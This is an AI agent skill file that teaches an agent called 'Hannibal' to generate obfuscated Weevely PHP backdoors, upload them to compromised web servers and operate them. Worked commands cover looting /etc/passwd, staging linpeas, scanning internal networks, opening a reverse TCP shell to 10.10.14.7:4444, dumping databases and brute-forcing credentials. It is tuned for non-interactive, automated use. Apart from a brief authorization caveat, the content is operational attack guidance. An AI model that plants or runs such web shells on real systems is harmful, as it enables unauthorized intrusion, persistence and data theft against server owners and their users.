---
name: weevely
description: Use this skill whenever a task involves deploying or using a PHP web shell, establishing post-exploitation access on a compromised web server, generating a stealth/obfuscated PHP backdoor, connecting to an uploaded shell over HTTP, running commands through a web shell, pivoting/persisting/exfiltrating via a webshell, or any use of Weevely. Trigger on phrases like "generate a PHP web shell", "drop a webshell", "connect to the uploaded shell", "run commands through the web shell", "stealth PHP backdoor", "post-exploitation on the web server", "weevely shell", or any mention of weevely directly — even if the user doesn't name weevely explicitly but the task is creating or operating a PHP web shell on a compromised server.

---

# Weevely

## What It Is

Weevely is a stealth PHP web shell for post-exploitation. It generates a small, obfuscated, password-protected PHP agent that you upload to a writable, web-accessible path on a compromised server, then connects to it over normal HTTP to get a terminal-like session backed by 30+ built-in modules (file ops, SQL, network pivoting, persistence, audit).

**Check installed:** `weevely --help` (or `which weevely`)
**No root required** to run Weevely locally. The privileges you get on the target equal the privileges of the web-server user (e.g. `www-data`) executing the PHP — Weevely does not itself escalate.

---

## How It Works

1. **Generate** — `weevely generate <password> <outfile>` creates an obfuscated PHP agent encrypted/authenticated with the chosen password.
2. **Upload** — you place that `.php` file on the target via whatever vuln you have (file upload, LFI-to-RCE, misconfig) at a path the web server will execute.
3. **Connect** — `weevely <url> <password>` opens an interactive session; each command is sent as an HTTP request, executed by the PHP agent, and the (obfuscated) response returned.
4. **Modules** — inside the session, `:`-prefixed module commands extend beyond shell exec (download files, run SQL, scan/pivot, install persistence).
5. **Stealth** — traffic looks like ordinary HTTP requests and the agent payload is obfuscated to evade casual detection and simple signatures.

**Default behavior:** there is no default action — you either `generate` a shell or connect to one. Connecting drops you into an interactive prompt; pass a trailing command to run a single command non-interactively and exit.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell.
  - Generate: `weevely generate <password> <outfile>`
  - Interactive connect: `weevely <url> <password>` (blocks on a prompt — avoid for automation)
  - **One-shot command (preferred for agents):** `weevely <url> <password> <command>` runs one command and exits, so it never hangs.
- **Privileges:** local Weevely needs none. On-target privileges = the web server user. Use `:audit.*` modules to look for local privesc.
- **Timeouts:** generation is instant; each remote command is one HTTP round-trip — typically 1–10s but depends on target latency and command runtime. Bound long-running module calls with a timeout.
- **Exit codes:** `0` = command sent and a valid response decoded; non-zero = error (unreachable URL, wrong password, agent not executing PHP, network failure).
- **Nothing found vs failure:** a command returning empty output with exit `0` ran but produced nothing. Connection refused, an HTTP error page, or a decode/password error = the shell isn't reachable/working — re-check upload path, PHP execution, and password.
- **Cleanup:** the uploaded `.php` agent is a persistent artifact on the target — **remove it** when the engagement ends. Weevely also keeps per-session data locally (`~/.weevely/`, including `sessions/`); clear it for a clean slate.
- **Chain output to:** Metasploit/`:backdoor.*` for a full pivot, proxychains via `:net.proxy`, hashcat/John on credentials looted with `:file.download`/`:sql.*`, and local privesc tooling once you have command exec.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Create a shell agent | `weevely generate <password> shell.php` |
| Create agent disguised in existing file | `weevely generate <password> -agent <type> out.php` (see `--help`) |
| Connect interactively | `weevely http://target/shell.php <password>` |
| Run ONE command non-interactively | `weevely http://target/shell.php <password> "id"` |
| Download a file from target | (in session) `:file.download /etc/passwd ./passwd` |
| Upload a file to target | (in session) `:file.upload ./tool.sh /tmp/tool.sh` |
| Get a reverse TCP shell / pivot | (in session) `:backdoor.tcp <lhost> <lport>` |
| Scan internal hosts through the shell | (in session) `:net.scan <cidr> <ports>` |
| Interactive SQL client on target DB | (in session) `:sql.console -user <u> -pass <p>` |
| Check for local privesc | (in session) `:audit.suidsgid`, `:audit.etcpasswd` |
| System info | (in session) `:system.info` |

---

## Generating the Agent

```bash
weevely generate <password> <outfile>
```

| Argument / option | Description |
|-------------------|-------------|
| `<password>` | Password that authenticates the connection and seeds obfuscation |
| `<outfile>` | Path to write the generated `.php` agent |
| `-agent <name>` | Use a specific agent obfuscator/template (see `weevely generate --help`) |
| `-obfuscator <name>` | Choose the obfuscation method |

> The agent is a self-contained PHP file. It must be uploaded to a location the web server will execute as PHP (PHP execution enabled, not blocked by config) for the connect step to work.

---

## Connecting

```bash
weevely <url> <password> [command]
```

| Argument | Description |
|----------|-------------|
| `<url>` | Full URL to the uploaded agent (e.g. `http://target/uploads/shell.php`) |
| `<password>` | The password used at generation |
| `[command]` | Optional — run a single command and exit (non-interactive; ideal for agents). Omit for an interactive prompt. |

Useful connect-time options (confirm with `weevely --help`): proxy settings and custom HTTP headers/cookies for blending in or routing through an intercepting proxy.

---

## Built-in Modules (inside the session)

Modules are called with a `:` prefix. Categories:

| Module prefix | Examples | Purpose |
|---------------|----------|---------|
| `:system.*` | `:system.info`, `:system.procs` | Host/recon info |
| `:file.*` | `:file.ls`, `:file.download`, `:file.upload`, `:file.read`, `:file.edit`, `:file.cd` | File operations |
| `:shell.*` | `:shell.sh`, `:shell.php`, `:shell.su` | Run shell/PHP commands, switch user |
| `:sql.*` | `:sql.console`, `:sql.query`, `:sql.dump` | Interact with a database the host can reach |
| `:net.*` | `:net.scan`, `:net.proxy`, `:net.ifconfig`, `:net.phpproxy` | Network recon and pivoting through the shell |
| `:audit.*` | `:audit.suidsgid`, `:audit.etcpasswd`, `:audit.filesystem` | Find local privesc / misconfig |
| `:backdoor.*` | `:backdoor.tcp`, `:backdoor.reversetcp`, `:backdoor.meterpreter` | Spawn additional shells / pivots |
| `:bruteforce.*` | `:bruteforce.sql`, `:bruteforce.sqlusers` | Credential brute-forcing from the target |

> Module names and arguments vary by Weevely version. List/inspect them in-session with `help` and per-module `:<module> -h`. Confirm anything uncertain with `weevely --help`.

---

## Common Commands

```bash
# Generate an obfuscated, password-protected PHP agent
weevely generate s3cr3tPass shell.php

# (Upload shell.php to a writable, PHP-executing path via your access vector)

# Verify the shell works with a single non-interactive command
weevely http://target.local/uploads/shell.php s3cr3tPass "id"

# Open an interactive session
weevely http://target.local/uploads/shell.php s3cr3tPass

# --- inside the interactive session ---
:system.info                                  # host/PHP/OS details
:file.ls /var/www                             # list web root
:file.download /etc/passwd ./passwd           # loot a file locally
:file.upload ./linpeas.sh /tmp/linpeas.sh     # stage a tool
:audit.suidsgid                               # hunt local privesc
:net.scan 10.0.0.0/24 22,80,445               # scan internal network through the shell
:sql.console -user root -pass toor            # interactive DB client
:backdoor.reversetcp 10.10.14.7 4444          # pivot to a reverse shell
```

---

## Caveats

- **Authorization is mandatory.** Uploading a web shell to a server you do not own or lack explicit written authorization to test is a serious computer-crime offense. Operate only within a scoped, authorized engagement, and document where you place the agent.
- **The uploaded `.php` is evidence and a liability — remove it.** Leaving a live, password-protected web shell behind is dangerous (others may find/abuse it) and out of scope. Clean it up; clear local `~/.weevely/` session data too.
- **PHP execution must be enabled** at the upload path. If the directory blocks PHP, serves it as text, or the upload lands outside the web root, the connect step fails.
- **Privilege equals the web-server user.** You inherit `www-data`/`apache` rights, not root — use `:audit.*` and standard privesc to go further.
- **Stealthy, not invisible.** Traffic looks like HTTP and the agent is obfuscated, but WAFs, EDR, file-integrity monitoring, and log review can still detect the upload and the command patterns.
- **Password and URL must match the generated agent exactly** — a mismatch returns errors or garbage, not a session.
- **Module/flag drift between versions.** Confirm module names and generation options with `weevely --help` and in-session `help`.
